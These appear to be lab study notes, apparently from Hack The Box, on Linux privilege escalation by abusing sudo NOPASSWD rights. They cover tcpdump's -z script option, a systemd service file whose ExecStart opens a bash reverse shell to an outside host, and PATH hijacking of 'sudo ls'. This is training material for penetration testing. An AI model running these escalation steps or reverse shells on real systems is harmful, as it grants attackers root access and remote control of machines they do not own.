
Sometimes, we are allowed to run some app or script as sudo without password, for example:
```
htb_student@NIX02:~$ sudo -l

Matching Defaults entries for sysadm on NIX02:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User sysadm may run the following commands on NIX02:
    (root) NOPASSWD: /usr/sbin/tcpdump
```

It is worth checking if the allowed app (tcpdump in above example) is one of the GTFObins that we can use for privilege escalation, tcpdump without AppArmor would allow us to provide a script to be executed using the -z parameter, which we can create a reverse shell named .test and can be executed with below syntax:
```
sudo /usr/sbin/tcpdump -ln -i ens192 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

Another example would be systemctl, if we are able to point the service to whjatever service file:
```
[Service]
Type=oneshot
ExecStart=/path/to/command
[Install]
WantedBy=multi-user.target
#Echo the above to a .service file
systemctl link /path/to/temp-file.service
systemctl enable --now /path/to/temp-file.service
###Example Service File (Gives a revshell)
[Service]
Type=oneshot
ExecStart=/bin/bash -c '/bin/bash -i >& /dev/tcp/<ip>/<port> 0>&1'
[Install]
WantedBy=multi-user.target
```
If we are only able to edit an existing service, modify service type and ExecStart then we are good to go, remember we need to use the following to trigger after edit:
```
systemctl daemon-reload
systemctl restart <service_name>
```

```
We can also abuse sudo right if it is granted in a laxed way, take a look at example below:
```
csmith@NIX02:~$ sudo -l

Matching Defaults entries for sysadm on NIX02:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User csmith may run the following commands on NIX02:
    (root) NOPASSWD: ls
```

The above permission is granted in a very lax way, combined with the technique to add current directory to PATH mentioned at [[Abusing built-in functionality]], we can create a reverse shell named ls and simply run:

```
sudo ls
```